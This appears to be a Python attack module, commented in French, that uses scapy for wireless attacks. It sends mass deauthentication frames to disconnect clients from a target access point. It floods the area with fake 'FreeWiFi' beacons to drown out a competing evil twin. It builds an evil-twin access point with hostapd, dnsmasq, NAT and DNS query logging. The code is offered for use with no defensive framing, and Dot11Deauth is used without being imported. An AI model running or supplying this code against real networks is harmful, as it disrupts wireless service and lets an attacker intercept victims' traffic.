"""Transmission : deauth massif, flood de balises, evil twin (hostapd + dnsmasq)."""
import os
import random
import string
import subprocess
import time

from scapy.all import (Dot11, Dot11Beacon, Dot11Elt, RadioTap, RandMAC,
                       sendp)


def deauth_flood(iface: str, bssid: str, rounds: int = 20, count: int = 3):
    for _ in range(rounds):
        sendp(RadioTap() /
              Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff",
                    addr2=bssid, addr3=bssid) /
              Dot11Deauth(reason=7),
              iface=iface, count=count, inter=0.05, verbose=False)
        time.sleep(0.3)


def beacon_flood(iface: str, duration: int = 30, ssid_prefix: str = "FreeWiFi"):
    """Sature le voisinage de faux SSID (utile pour noyer un evil twin concurrent)."""
    end = time.time() + duration
    while time.time() < end:
        ssid = f"{ssid_prefix}-{''.join(random.choices(string.digits, k=4))}"
        pkt = (RadioTap() /
               Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                     addr2=str(RandMAC()), addr3=str(RandMAC())) /
               Dot11Beacon(cap=0x0411) /
               Dot11Elt(ID=0, info=ssid) /
               Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96") /
               Dot11Elt(ID=3, info=b"\x06"))
        sendp(pkt, iface=iface, verbose=False)
        time.sleep(0.05)


def evil_twin(iface: str, ssid: str, channel: int, upstream: str,
              workdir: str = "/tmp/eviltwin") -> subprocess.Popen:
    """AP jumeau : hostapd + dnsmasq, NAT vers l'interface amont."""
    os.makedirs(workdir, exist_ok=True)
    hostapd_conf = os.path.join(workdir, "hostapd.conf")
    with open(hostapd_conf, "w") as f:
        f.write(f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
wmm_enabled=1
auth_algs=1
ignore_broadcast_ssid=0
""")

    dns_conf = os.path.join(workdir, "dnsmasq.conf")
    with open(dns_conf, "w") as f:
        f.write("""interface=%s
dhcp-range=10.66.0.10,10.66.0.200,12h
dhcp-option=3,10.66.0.1
dhcp-option=6,10.66.0.1
server=1.1.1.1
log-queries
""" % iface)

    subprocess.run(["ip", "link", "set", iface, "up"], check=False)
    subprocess.run(["ip", "addr", "add", "10.66.0.1/24", "dev", iface], check=False)
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=False)
    subprocess.run(["iptables", "-t", "nat", "-A", "POSTROUTING",
                    "-o", upstream, "-j", "MASQUERADE"], check=False)

    subprocess.Popen(["dnsmasq", "-C", dns_conf, "--no-daemon"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.5)
    return subprocess.Popen(["hostapd", hostapd_conf])